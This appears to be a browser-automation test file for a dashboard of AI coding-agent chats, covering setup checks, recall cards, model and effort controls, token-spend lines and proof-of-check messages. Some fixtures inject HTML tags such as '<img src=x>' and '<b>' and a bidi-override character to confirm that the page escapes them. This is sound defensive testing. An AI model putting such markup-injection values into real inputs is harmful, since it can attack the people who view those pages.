  await post({ setup: { rows: [{ id: 'github', state: 'problem', title: 'GitHub', found: '<img src=x>', fix: 'Run gh auth login in a terminal.' }, { id: 'codex', state: 'off', title: 'Codex', found: 'No folder', fix: '' }] } }); await run('__step(5)')
  check('each row says its state in words, its finding and what to do', await run(`[...document.querySelectorAll('#items .setup')].map(r => r.textContent).join('|')`) === 'ProblemGitHub<img src=x>Run gh auth login in a terminal.|OffCodexNo folder' && await run(`!document.querySelector('#items img')`))
  await sent(); await click('#items .act'); check('Check again asks once more', (await sent()) === '{"setup":true}' && await text('#items .empty') === 'Checking…')
  await post({ setup: { error: 'no answer' } }); check('a failed check says so', await text('#items .empty') === 'Could not check: no answer')
  await click('#tabs [data-tab=needs]'); check('a tab leads back', await run(`document.querySelectorAll('#items .item[data-person]').length`) === 4)
  await post(office(0)); await run('__step(5)')
  await sent(); check('an empty office offers the setup check', await run(`[...document.querySelectorAll('#items .act')].map(b => b.textContent).join()`) === 'See a demo,Check setup')
  await run(`[...document.querySelectorAll('#items .act')][1].click(); __step(5)`); check('from there too', (await sent()) === '{"setup":true}')
}

// Where a chat was left off: what was asked and what came of it, on the card, and a way to find it by those words
async function checkRecall(check) {
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), isHidden = sel => run(`getComputedStyle(document.querySelector('${sel}')).display === 'none'`)
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: false })
  const now = office(12).now, asks = [{ text: 'Make the <b>total</b> right.', at: now - 3600000 }, { text: 'yes', at: now - 1800000 }], ended = { text: 'It counts once now.', at: now - 1200000 }
  const with0 = (patch, recall) => { const d = office(12); d.needs = d.needs.filter(n => n.person !== 'p0'); Object.assign(d.people[0], { status: 'idle', now: null, lastAction: null, blocker: null, stopped: '', recall, ...patch }); return d }
  await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(with0({}, { asked: asks, answered: ended })); await run(`__step(10); document.querySelector('#tabs [data-tab=team]').click(); __step(5); document.querySelector('#list [data-id=p0]').click(); __step(5)`)
  check('the card says what was asked and what came of it', await run(`[...document.querySelectorAll('#card .recall p')].map(p => p.textContent).join('|')`) === 'You asked 1h agoMake the <b>total</b> right.|You asked 30m agoyes|Claude answered 20m agoIt counts once now.' && await run(`!document.querySelector('#card .recall b')`))
  check('in place of a screen with nothing on it', await isHidden('#screen') && await isHidden('#card .doing'))
  await post(with0({ status: 'thinking' }, { asked: asks.slice(0, 1), answered: null })); await run('__step(5)'); check('at work the screen is back, with the request', !await isHidden('#screen') && (await text('#card .recall')).startsWith('You asked 1h ago'))
  await post(with0({ stopped: 'error' }, { asked: asks, answered: ended })); await run('__step(5)'); check('one that stopped still says so', await text('#card .doing') === 'Stopped: the provider failed')
  await post(with0({ tool: 'codex' }, { asked: asks, answered: ended })); await run('__step(5)'); check('Codex is named', (await text('#card .recall p:last-child')).startsWith('Codex answered'))
  await post(with0({}, null)); await run('__step(5)'); check('without a request nothing is made up', await isHidden('#card .recall') && !await isHidden('#screen'))
  const d = with0({}, { asked: asks, answered: ended }); d.people[1].files = [{ path: 'src/deep/ledger.ts', at: now, via: 'edit' }]; await post(d); await run('__step(5)')
  const found = words => run(`(() => { const f = document.querySelector('#find'); f.value = '${words}'; f.oninput(); __step(5); return [...document.querySelectorAll('#groups li')].filter(l => !l.hidden && l.querySelector('[data-id]')).map(l => l.querySelector('[data-id]').dataset.id).join() })()`)
  await run(`document.querySelector('#card .close').click(); document.querySelector('#switch').click(); __step(5)`)
  check('somebody is found by a file they changed', await found('ledger') === 'p1'); d.home = [{ id: 'gone', name: 'Lead', task: 'Old', agentId: '', at: now, last: '', files: [{ path: 'src/deep/invoice.ts', at: now, via: 'edit' }], recall: null }]; await post(d); await run('__step(5)'); check('also when they went home', await found('invoice') === 'gone'); check('a folder finds nobody until a slash is typed', await found('deep') === '' && await found('deep/ledger') === 'p1'); check('and by what they were asked', await found('total</b> right') === 'p0')
  await size(414, 800); await run(`document.querySelector('#find').value = ''; document.querySelector('#find').oninput(); document.querySelector('#groups [data-id=p0]').click(); __step(10)`); check('it fits a narrow panel', await run(`(() => { const r = document.querySelector('#card .recall').getBoundingClientRect(), c = document.querySelector('#card').getBoundingClientRect(); return r.left >= c.left && r.right <= c.right })()`)); await size(1400, 900)
}

// What a whole chat used, and what a chat that rested long reads again: on the card, the row and nowhere louder
// The lists Paseo gives, made up; "old" is a model it folds away
const MODELS = [
  { id: 'big', label: 'Big 5', thinkingOptions: [{ id: 'low', label: 'Low' }, { id: 'xhigh', label: 'XHigh' }] },
  { id: 'small', label: 'Small 5', aliases: ['tiny'], thinkingOptions: [{ id: 'low', label: 'Low' }, { id: 'mid_way' }] },
  { id: 'plain', label: 'Plain 1', legacy: true }, { id: 'hidden', label: 'Hidden', isSelectable: false },
]
// What the panel tells the page about the open card, and what it lets through to the chat
async function checkTuner(check, { app, full, props, reading, posted }) {
  const was = { ...app }, told = [], agent = { provider: 'claude', model: 'big', thinking: 'xhigh' }, asked = []
  let settle = async () => {}
  const composer = { agent, setModel: id => (told.push(['model', id]), settle(id)), setThinking: id => (told.push(['effort', id]), settle(id)) }
  Object.assign(app, { card: '', listed: MODELS, composers: { 'agent-1': [composer] }, paseo: { providers: { listModels: async provider => (asked.push(provider), { models: MODELS }) } } })
  app.query = options => String(options.queryKey[0]) === 'office-models' ? { data: options.enabled ? (app.models = options, app.listed) : undefined } : { data: reading, error: app.error, isFetchedAfterMount: false, refetch: () => {} }
  const lead = reading.people[0], before = { lead: lead.lead, agentId: lead.agentId }; Object.assign(lead, { lead: true, agentId: 'agent-1' })
  const walk = node => Array.isArray(node) ? node.forEach(walk) : typeof node?.type === 'function' ? walk(node.type(node.props)) : node?.props && (node.type === 'HtmlFrame' && (app.frame = node.props), walk(node.props.children))
  const mount = card => {
    const effects = []; posted.length = 0
    Object.assign(app, { state: v => [v === '' ? card : typeof v === 'function' ? v() : v, now => { if (v === '') app.card = now }], effect: run => effects.push(run) })
    walk({ type: full.addAgentPanel.Component, props }); app.frame.ref.current = { postMessage: m => posted.push(m) }
    for (const run of effects) run()
    return posted.find(m => m.tuning)?.tuning
  }
  const wait = () => new Promise(r => setImmediate(r)), tune = async (person, kind, id) => { posted.length = 0; told.length = 0; app.frame.onMessage({ tune: { person, kind, id, turn: 7 } }); await wait(); return JSON.stringify([told, posted.map(m => m.tuned)]) }
  const result = (kind, status, reason = '') => ({ person: lead.id, kind, turn: 7, status, reason })
  const { offer } = mount(lead.id) || {}
  check('the panel offers what Paseo lists, in its names', JSON.stringify(offer) === JSON.stringify({ model: 'big', models: [{ id: 'big', label: 'Big 5', isOld: false }, { id: 'small', label: 'Small 5', isOld: false }, { id: 'plain', label: 'Plain 1', isOld: true }], effort: 'xhigh', efforts: [{ id: 'low', label: 'Low' }, { id: 'xhigh', label: 'Extra high' }], isUnfit: false }))
  await app.models.queryFn(); check("the list is asked for that chat's provider", asked.join() === 'claude' && app.models.queryKey.join() === 'office-models,claude')
  check('a listed model is set on that chat, and then said to be', await tune(lead.id, 'model', 'small') === JSON.stringify([[['model', 'small']], [result('model', 'done')]]))
  check('and so is an effort', await tune(lead.id, 'effort', 'low') === JSON.stringify([[['effort', 'low']], [result('effort', 'done')]]))
  check('nothing outside the list is', await tune(lead.id, 'model', 'hidden') === JSON.stringify([[], [result('model', 'refused')]]) && await tune(lead.id, 'effort', 'mid_way') === JSON.stringify([[], [result('effort', 'refused')]]))
  check('nor another kind of setting, or half a wish', await tune(lead.id, 'mode', 'low') === '[[],[]]' && await tune(lead.id, 'model') === '[[],[]]')
  const lost = (person, kind = 'model') => JSON.stringify([[], [{ person, kind, turn: 7, status: 'failed' }]])
  check('nor for somebody whose card is not open', await tune('p1', 'model', 'small') === lost('p1'))
  settle = async () => { throw new Error('No\u202e access\n' + 'x'.repeat(300)) }
  const [, [refusal]] = JSON.parse(await tune(lead.id, 'model', 'small')); check("a refusal passes on the provider's words, short and on one line", refusal.status === 'failed' && refusal.reason.startsWith('No access xx') && refusal.reason.length === 200)
  settle = async () => {}
  app.error = new Error('gone'); mount(lead.id); check('nothing is set on a reading that failed', await tune(lead.id, 'model', 'small') === lost(lead.id)); app.error = undefined
  agent.thinking = 'xhigh'; agent.model = 'tiny'; const kept = mount(lead.id).offer
  check('an effort the model does not offer is kept in sight and marked, and an alias is its model', kept.model === 'small' && kept.isUnfit && kept.efforts.map(e => e.label).join() === 'Low,Mid way,Extra high')
  agent.model = 'gone-1'; const stray = mount(lead.id).offer; check('a model no longer listed is still shown, without efforts', stray.models[0].id === 'gone-1' && stray.model === 'gone-1' && !stray.efforts.length)
  agent.model = 'big'; agent.thinking = null; check('an effort Paseo does not know is not offered', !mount(lead.id).offer.efforts.length); agent.thinking = 'low'
  app.listed = []; check('an empty list offers nothing', mount(lead.id).offer === null); app.listed = undefined; check('nor does a failed one', mount(lead.id).offer === null); app.listed = MODELS
  check('no card, no question', !mount('') && !app.composers.none)
  lead.lead = false; check("a helper is offered nothing, though it carries its lead's chat", !mount(lead.id) && await tune(lead.id, 'model', 'small') === lost(lead.id)); lead.lead = true
  lead.agentId = ''; check('nor is a chat outside Paseo', !mount(lead.id) && await tune(lead.id, 'model', 'small') === lost(lead.id))
  app.frame.onMessage({ card: 'p3' }); check('the page says whose card is open', app.card === 'p3'); app.frame.onMessage({ card: 4 }); check('and only by name', app.card === 'p3'); app.frame.onMessage({ ready: true }); check('a page that starts anew has none open', app.card === '')
  Object.assign(lead, before); for (const key of Object.keys(app)) if (!(key in was)) delete app[key]
  Object.assign(app, was)
}
// The model and effort on the card
async function checkTuning(check) {
  const text = sel => run(`document.querySelector('#card ${sel}').textContent`), isOff = (sel, key = 'hidden') => run(`document.querySelector('#card ${sel}').${key}`), box = '.tuning', model = '[data-kind=model]', effort = '[data-kind=effort]'
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false })
  const chat = (patch = {}) => { const d = office(12); Object.assign(d.people[0], { lead: true, agentId: 'agent-1', role: 'Team lead', model: 'claude-big-5', status: 'idle', context: null, cold: null, ...patch }); return d }
  const offer = { model: 'big', models: [{ id: 'big', label: 'Big 5' }, { id: 'small', label: 'Small 5' }, { id: 'old', label: 'Old 4', isOld: true }], effort: 'low', efforts: [{ id: 'low', label: 'Low' }, { id: 'xhigh', label: 'Extra high' }], isUnfit: false }
  const tell = async (patch = {}, person = 'p0') => { await post({ tuning: { person, offer: patch && { ...offer, ...patch } } }); await run('__step(5)') }, end = async more => { await post({ tuned: { person: 'p0', kind: 'model', turn: await run('__turn'), status: 'done', reason: '', ...more } }); await run('__step(5)') }
  const pick = (sel, id) => run(`{ const s = document.querySelector('#card ${sel}'); s.value = ${JSON.stringify(id)}; s.dispatchEvent(new Event('change')) }`), value = sel => run(`document.querySelector('#card ${sel}').value`)
  const start = async () => { await open('#virtual'); await run('__step(2)'); await run(`window.__asked = []; addEventListener('message', e => { if (e.data.tune) window.__turn = e.data.tune.turn; if ('card' in e.data || 'tune' in e.data) __asked.push(JSON.stringify(e.data)) })`) }
  const asked = async () => { await delivered(); return run(`__asked.splice(0).join(' ')`) }
  const openCard = async () => { await run(`{ const t = document.querySelector('#tabs [data-tab=team]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(10) }`); await run(`document.querySelector('#list [data-id=p0]').click(); __step(10)`) }
  await size(1400, 900); await start(); await post(chat()); await run('__step(10)'); await openCard()
  check('the panel is told whose card is open, once', await asked() === '{"card":"p0"}'); await post(chat()); await run('__step(5)'); check('and not with every reading', await asked() === '')
  check('without a list the model is text and there is no control', await isOff(box) && (await text('.role')).includes('big-5'))
  await tell({}, 'p1'); check('a list for somebody else changes nothing', await isOff(box))
  await tell(); check('with one, both controls show what is set', !await isOff(box) && await value(model) === 'big' && await value(effort) === 'low' && !(await text('.role')).includes('big-5'))
  await tell({ model: 'small' }, 'p1'); check('a late list of another card does not take its place', !await isOff(box) && await value(model) === 'big')
  check('they are named, and older models are apart', await run(`[...document.querySelectorAll('#card .tuning label')].map(l => l.firstChild.textContent.trim()).join() + '|' + [...document.querySelectorAll('#card .tuning optgroup')].map(g => g.label + ':' + g.textContent).join()`) === 'Model,Effort|Older models:Old 4')
  await run(`window.__option = document.querySelector('#card ${model} option')`); await post(chat()); await tell(); check('a redraw leaves the list alone', await run(`__option.isConnected`))
  await pick(model, 'small'); check('a pick asks the panel for that chat only', (await asked()).replace(/\d{9,}/, 'N') === '{"tune":{"person":"p0","kind":"model","id":"small","turn":N}}')
  check('until it is answered the card says Changing, and the effort waits', await text('.said') === 'Changing…' && await isOff(effort, 'disabled') && await value(model) === 'small')
  await post(chat()); await run('__step(5)'); check('and a reading does not put the old one back', await value(model) === 'small')
  await tell({ model: 'old' }); await end(); check('then it shows what Paseo set, not what was picked', await value(model) === 'old' && await text('.said') === 'Model is Old 4, not the one you picked.' && !await isOff(effort, 'disabled'))
  await tell(); await pick(effort, 'xhigh'); await end({ kind: 'effort', status: 'failed', reason: 'No <b>access</b>' }); check("a refusal keeps the old one and gives the provider's words as text", await value(effort) === 'low' && await text('.said') === 'Not changed: No <b>access</b>' && await run(`!document.querySelector('#card .said b')`))
  await pick(effort, 'xhigh'); await end({ kind: 'effort', status: 'refused' }); check('without words it says to try again', await text('.said') === 'Could not change it. Try again')
  await post(chat({ status: 'working' })); await tell({ effort: 'xhigh' }); await pick(effort, 'xhigh'); await end({ kind: 'effort' }); check('in the middle of a turn it says so', await text('.said') === 'Effort is now Extra high. A turn that is running may finish on the old one.')
  await post(chat()); await run('__step(5)'); const rested = await text('.said'); await post(chat({ status: 'working' })); await run('__step(5)'); check('but not of a turn that starts later', rested === 'Effort is now Extra high.' && await text('.said') === rested)
  await post(chat()); await tell(); await pick(model, 'small'); await asked(); const first = await run('__turn'); await pick(model, 'old'); await asked(); await end({ turn: first, status: 'failed', reason: 'late' })
  check('of two quick picks the result of the first says nothing', await text('.said') === 'Changing…' && await value(model) === 'old'); await tell({ model: 'old' }); await end(); check('and the last one counts', await text('.said') === 'Model is now Old 4.')
  // Paseo starts Claude anew for some changes, and a reading in between has nobody
  const empty = chat(); empty.people.shift(); await post(empty); await run('__step(5)'); check('the card stays while the chat starts anew after a change', !await run(`document.querySelector('#card').hidden`)); await post(chat()); await run('__step(5)')
  // Real keys: a closed list picks by its first letter
  await tell(); await asked(); await run(`document.querySelector('#card ${model}').focus()`)
  for (const key of ['s', 'o']) { await send('Input.dispatchKeyEvent', { type: 'keyDown', key, code: 'Key' + key.toUpperCase(), windowsVirtualKeyCode: key.toUpperCase().charCodeAt(0), text: key }); await send('Input.dispatchKeyEvent', { type: 'keyUp', key, code: 'Key' + key.toUpperCase() }) }
  check('a stray letter picks nothing', await asked() === '' && await value(model) === 'big')
  await post({ error: 'lost' }); await run('__step(5)'); await pick(model, 'small'); check('an office out of date keeps the focus and sends nothing', await run(`document.activeElement === document.querySelector('#card ${model}')`) && await asked() === '' && await value(model) === 'big' && await text('.said') === 'Could not change it. Try again'); await post(chat()); await run('__step(5)')
  await post(chat({ agentId: '' })); await run('__step(5)'); check('a chat that left Paseo loses the controls', await isOff(box)); await post(chat({ lead: false })); await run('__step(5)'); check('and a helper has none', await isOff(box)); await post(chat()); await run('__step(5)')
  await tell({ effort: 'off', efforts: [...offer.efforts, { id: 'off', label: 'Off' }], isUnfit: true }); check('an effort the model lacks is said', await text('.unfit') === "Big 5 doesn't offer Off. Pick another effort.")
  await tell({ efforts: [] }); check('a model without efforts has no effort control', await run(`document.querySelector('#card ${effort}').parentElement.hidden`) && !await isOff(box))
  await tell()
  const cost = async patch => { await post(chat(patch)); await run('__step(5)'); return await isOff('#tuning-cost') ? '' : text('#tuning-cost') }
  check('a large chat says what a change can cost', await cost({ context: { used: 320000, compactions: 0 } }) === 'Changing the model or effort can make the next message read about 320k tokens again.'); await shot('tuning-wide')
  await size(400, 800); await run('__step(10)'); await shot('tuning-narrow'); check('it fits a narrow panel', await run(`[...document.querySelectorAll('#card .tuning *')].filter(e => e.offsetWidth).every(e => { const a = e.getBoundingClientRect(), b = document.querySelector('#card').getBoundingClientRect(); return a.left >= b.left && a.right <= b.right })`)); await size(1400, 900)
  check('a small one says nothing', await cost({ context: { used: 149000, compactions: 0 } }) === '' && await cost() === '')
  check('nor does a cold one, which has its own line', await cost({ context: { used: 320000, compactions: 0 }, cold: { since: 1, tokens: 320000 } }) === '')
  await asked(); await run(`document.querySelector('#card .close').click(); __step(5)`); check('closing the card says so', await asked() === '{"card":""}')
  await post(chat({ agentId: '' })); await openCard(); check('a chat outside Paseo has none', await isOff(box)); await run(`document.querySelector('#card .close').click()`); await post(chat()); await openCard(); check('a card opened again waits for its lists', await isOff(box) && await text('.said') !== 'Changing…')
  await tell(); await post({ error: 'lost' }); await run('__step(5)'); check('an office out of date changes nothing', await isOff(model, 'disabled') && await isOff(effort, 'disabled'))
  await post(empty); await run('__step(5)'); check('but without a change the card of a chat that ended closes', await run(`document.querySelector('#card').hidden`)); await post(chat()); await openCard(); await tell()
  const away = chat(); away.people.shift(); away.home = [{ id: 'p0', name: 'Worker 0', task: 'A task', agentId: 'agent-1', at: away.now, last: '', place: null, review: null, checkout: null, answer: null, recall: null, files: [] }]; await post(away); await run('__step(5)'); check('somebody who went home has none', await isOff(box) && !await run(`document.querySelector('#card').hidden`))
}
async function checkSpend(check) {
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), isHidden = sel => run(`document.querySelector(${JSON.stringify(sel)}).hidden`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false })
  const now = office(12).now, used = { tokens: 9400000, byHelpers: 5828000, helpers: 7, isAtLeast: false }, cold = { since: now - 2 * 3600000, tokens: 320000 }, holds = { used: 310000, compactions: 1 }
  const chat = (patch = {}) => { const d = office(12); Object.assign(d.people[0], { usage: used, context: holds, cold: null, ...patch }); return d }
  const context = async patch => { await post(chat(patch)); await run('__step(5)'); return await isHidden('#card .context') ? '' : text('#card .context') }
  const openTab = async () => { await run(`const t = document.querySelector('#tabs [data-tab=team]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(10)`) }
  await size(1400, 900); await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(chat()); await run('__step(10)'); await openTab(); await click('#list [data-id=p0]')
  check('a lead card says what the chat used, its helpers, and what it holds', await context() === '9.4M tokens used, 62% by 7 helpers · holds 310k now, compacted once')
  check('one helper is one', await context({ usage: { ...used, helpers: 1 } }) === '9.4M tokens used, 62% by 1 helper · holds 310k now, compacted once')
  check('without helpers there is no share', await context({ usage: { ...used, helpers: 0, byHelpers: 0 } }) === '9.4M tokens used · holds 310k now, compacted once')
  check('a tiny share is under 1%', (await context({ usage: { ...used, byHelpers: 1000 } })).includes(', under 1% by 7 helpers'))
  check('a share is never 100%', (await context({ usage: { ...used, byHelpers: used.tokens - 1 } })).includes(', 99% by 7 helpers'))
  check('a total with a log missing says At least', (await context({ usage: { ...used, isAtLeast: true } })).startsWith('At least 9.4M tokens used'))
  check('999,600 tokens read as 1.0M', (await context({ usage: { ...used, tokens: 999600 } })).startsWith('1.0M tokens used'))
  check('a thousand million is a B', (await context({ usage: { ...used, tokens: 6771903888 } })).startsWith('6.8B tokens used'))
  check('without a total the card says what the chat holds', await context({ usage: null }) === 'Holds 310k tokens now, compacted once')
  check('a total alone is shown', await context({ context: null }) === '9.4M tokens used, 62% by 7 helpers')
  check('with neither there is no line', await context({ usage: null, context: null }) === '')
  await context()
  check('the facts of a lead keep the cost and leave the tokens to that line', (await text('#card .facts')).startsWith('$4.18 · ') && !(await text('#card .facts')).includes('tokens'))
  await post(chat({ cost: undefined })); await run('__step(5)')
  check('and without a cost show no tokens at all', !(await text('#card .facts')).includes('tokens'))
  await post(chat({ cold })); await run('__step(5)')
  check('a cold chat says what the next message reads', !await isHidden('#card .cold') && await text('#card .cold') === 'Last reply 2h ago. Your next message reads about 320k tokens again. For a new task, a new chat reads less.')
  await shot('spend-card-wide')
  await post(chat()); await run('__step(5)'); check('a chat that is not cold has no such line', await isHidden('#card .cold'))
  await post(chat({ cold })); await run('__step(5)'); await click('#card .close'); await click('#list [data-id=p1]')
  check('a helper card says what it holds and keeps its tokens', await text('#card .context') === 'Holds 310k tokens now, compacted once' && (await text('#card .facts')).includes('841k tokens in') && await isHidden('#card .cold'))
  await click('#card .close')
  // Nothing about a cold chat asks for you
  const loud = () => run(`['#tabs', '#chips', '#counts', '#items', '#note'].map(s => document.querySelector(s).innerText).join('|')`)
  await post(chat()); await run('__step(10)'); const calm = await loud(); await post(chat({ cold })); await run('__step(10)')
  check('a cold chat adds no need, alert or chip', await loud() === calm)
  const home = { id: 'gone', name: 'Lead', task: 'Old task', agentId: '', at: now - 3 * 3600000, last: 'Ran the tests', place: null, usage: used, context: holds, cold }
  const listed = () => ({ ...chat({ cold }), home: [home], isList: true })
  await post(listed()); await click('#switch')
  const row = id => `#groups [data-id=${id}]`, line = 'Next message reads about 320k tokens again · 9.4M tokens used, 62% by 7 helpers'
  const height = id => run(`document.querySelector('${row(id)}').offsetHeight`)
  check('a lead row has the line, the cold part first, in full as its title', await text(row('p0') + ' .spend') === line && !await isHidden(row('p0') + ' .spend') && await run(`document.querySelector('${row('p0')} .spend').title`) === line)
  check('and reads it out', (await run(`document.querySelector('${row('p0')}').getAttribute('aria-label')`)).endsWith(', ' + line))
  check('a lead who went home has it too', await text(row('gone') + ' .spend') === line && !await isHidden(row('gone') + ' .spend'))
  check('a helper row has no third line and keeps its height', await isHidden(row('p1') + ' .spend') && await height('p1') === 50 && await height('p0') > 60)
  await shot('spend-list-wide')
  await post({ ...chat({ usage: null, cold }), isList: true }); await run('__step(5)'); check('a row with only a cold chat says only that', await text(row('p0') + ' .spend') === 'Next message reads about 320k tokens again')
  await post({ ...chat({ usage: null }), isList: true }); await run('__step(5)'); check('and one with neither is as before', await isHidden(row('p0') + ' .spend') && await height('p0') === 50)
  // A row must not grow under the pointer, which would move the rows below it
  const box = await run(`(() => { const b = document.querySelector('${row('p1')}').getBoundingClientRect(); return [b.x + 60, b.y + 20] })()`), point = (x, y) => send('Input.dispatchMouseEvent', { type: 'mouseMoved', x, y })
  await point(...box); await post(listed()); await run('__step(5)'); const isStill = await isHidden(row('p0') + ' .spend')
  await point(1, 899); await post(listed()); await run('__step(5)')
  check('the line waits until nobody is on the rows', isStill && !await isHidden(row('p0') + ' .spend'))
  await point(...box); const tall = await height('p0'), over = listed(); over.home = []; Object.assign(over.people[0], { usage: null, cold: null, steps: { done: 1, total: 3, text: 'Next', left: null } }); await post(over); await run('__step(5)')
  check('and there an old line goes, while a new bar moves no row', await text(row('p0') + ' .spend') === '' && await height('p0') === tall)
  await point(1, 899)
  await post(listed()); await run(`__step(5); document.querySelector('${row('gone')}').click(); __step(10)`)
  check('the card of a lead who went home shows both lines', !await isHidden('#card .context') && await text('#card .context') === '9.4M tokens used, 62% by 7 helpers · holds 310k now, compacted once' && !await isHidden('#card .cold') && (await text('#card .cold')).startsWith('Last reply 2h ago. '))
  await click('#card .close')
  await size(400, 800); await post(listed()); await run('__step(10)')
  check('at 400 px the row line is cut, not the page', await run(`(() => { const b = document.querySelector('${row('p0')}'), s = b.querySelector('.spend'); return b.scrollWidth <= b.clientWidth && s.scrollWidth > s.clientWidth && s.getBoundingClientRect().right <= 400 && document.documentElement.scrollWidth <= 400 })()`))
  await shot('spend-list-narrow')
  await click(row('p0'))
  check('and the card lines fit', await run(`(() => { const c = document.querySelector('#card'); return ['.context', '.cold'].every(s => { const e = c.querySelector(s); return !e.hidden && e.scrollWidth <= e.clientWidth && e.getBoundingClientRect().right <= c.getBoundingClientRect().right }) })()`))
  await shot('spend-card-narrow')
  await size(1400, 900); await visit(`http://127.0.0.1:${server.address().port}/?night#virtual`); await run('__step(2)'); await recordRequests(); await post(listed()); await run(`__step(10); document.querySelector('${row('p0')}').click(); __step(30)`)
  await shot('spend-night')
}

// When the office can't tell whether a check ran, it says why, on the card and in the team list
async function checkProofReasons(check) {
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`)
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: false })
  const shot = async name => (await run('window.__painted()'), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const proved = (patch, who) => {
    const d = office(12); d.needs = d.needs.filter(n => n.person !== 'p9')
    Object.assign(d.people[9], { status: 'idle', now: null, lastAction: null, blocker: null, canAskCheck: true, proof: { state: 'unknown', command: 'go test ./...', what: 'go test', reason: 'pipe', checkedAt: 0, editedAt: 1, ...patch }, ...who })
    return d
  }
  const say = async (patch) => { await post(proved(patch)); await run('__step(5)'); return text('#card .proof span') }
  const row = '#list [data-id=p9] small', line = '#card .proof span'
  const openRow = () => run(`const t = document.querySelector('#tabs [data-tab=team]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(10); document.querySelector('#list [data-id=p9]').click(); __step(30)`)
  const isShown = sel => run(`(() => { const e = document.querySelector('${sel}'); return !e.hidden && e.offsetHeight > 0 })()`)
  await size(1400, 900); await open('#virtual'); await run('__step(2)'); await post(proved()); await run('__step(10)'); await openRow()
  const words = {
    pipe: 'Ran go test, but a pipe hid the result', loop: 'Ran go test, but a loop or condition hid the result', after: 'Ran go test, but a later command hid the result',
    script: "Ran go test among other commands, so its result isn't clear",
    mixed: "Ran go test with other commands. One failed, can't tell which", tried: 'Ran go test, but the same command also changed files', empty: 'Ran go test, but it may have run no tests',
    folder: "Ran go test, but can't tell in which folder", background: 'Started go test in the background, no result yet', stopped: 'go test stopped before it gave a result', write: 'Ran go test, but files may have changed since',
  }
  for (const [reason, said] of Object.entries(words)) { const got = await say({ reason }); check(`the card says "${said}" (${got})`, got === said) }
  check('a check seen only on CI says so', await say({ state: 'none', reason: 'ci', command: '', what: '' }) === 'No check seen, only looked at CI')
  for (const [name, patch] of [['no reason', { reason: '' }], ['an unlisted reason', { reason: 'other' }], ['no name for the check', { what: '' }]]) check(`with ${name} it only says it can't tell`, await say(patch) === "Can't tell if this was checked")
  await say(); await shot('proof-wide')
  check('the card keeps the whole command on hover, and the muted colour', await run(`document.querySelector('${line}').title === 'go test ./...' && getComputedStyle(document.querySelector('${line}')).color === 'rgb(100, 113, 111)'`))
  check('an unknown check can be asked about', await isShown('#card .check') && await run(`!document.querySelector('#card .check').disabled`))
  check('and puts no sign over anybody', await run(`(() => { const t = [...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === 'Worker 9'); return t.children[1].hidden || t.dataset.blocker === 'work' })()`))
  await run(`document.querySelector('#card .close').click(); document.querySelector('#list [data-id=p9]').scrollIntoView({ block: 'center' }); __step(10)`)
  check('the team list says it too, in words', await text(row) === words.pipe && await isShown(row)); await shot('proof-list-wide')
  await run(`document.querySelector('#switch').click()`); await run('__step(10)')
  const listRow = '#groups [data-id=p9]', isSaid = async words => (await text(listRow + ' .does')).startsWith(words) && (await run(`document.querySelector('${listRow}').getAttribute('aria-label')`)).includes(words)
  check('the list view shows it and reads it out', await isSaid(words.pipe)); await shot('proof-listview')
  await post(proved({}, { status: 'working' })); await run('__step(5)')
  check('but not for somebody at work', !(await isSaid(words.pipe)))
  check('nor before a question', (await text('#groups [data-id=p4] .does')).startsWith('A task for worker 4'))
  await post(proved()); await run(`document.querySelector('#switch').click()`); await run('__step(10)')
  const long = 'x'.repeat(40), fits = (sel, box) => run(`(() => { const e = document.querySelector('${sel}'), r = e.getBoundingClientRect(), b = document.querySelector('${box}').getBoundingClientRect(); return e.offsetHeight > 0 && e.scrollWidth <= e.clientWidth + 1 && r.left >= b.left - 1 && r.right <= b.right + 1 && document.documentElement.scrollWidth <= 400 })()`)
  await size(400, 800); await open('#virtual'); await run('__step(2)'); await post(proved({ what: long })); await run('__step(10)')
  await run(`document.querySelector('#tabs [data-tab=team]').click(); __step(10); document.querySelector('#list [data-id=p9]').scrollIntoView({ block: 'center' }); __step(5)`)
  check('a long name fits the list on a phone', await fits(row, '#list [data-id=p9]')); await shot('proof-list-narrow')
  await openRow(); check('and the card', await fits(line, '#card')); await shot('proof-card-narrow')
  await size(1400, 900)
}

// The switches sit above the setup check, and Codex is asked only on a second, separate click
async function checkChoices(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  const answered = async (key, status) => { await post({ answered: { key, status } }); await run('__step(5)') }
  const flip = name => `[data-role="choice:${name}"]`, isOn = name => run(`document.querySelector('${flip(name)}').getAttribute('aria-checked') === 'true'`), isOff = sel => run(`document.querySelector('${sel}').disabled`)
  const on = { progress: true, notify: true, replies: true, explain: false, decide: false, workflow: false, codexReview: false, checkUpdates: true }
  const choosing = (patch = {}, canChange = true) => ({ ...office(12), choices: { canChange, on: { ...on, ...patch } } })
  await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(choosing()); await run('__step(10)'); await click('#open-setup'); await sent()
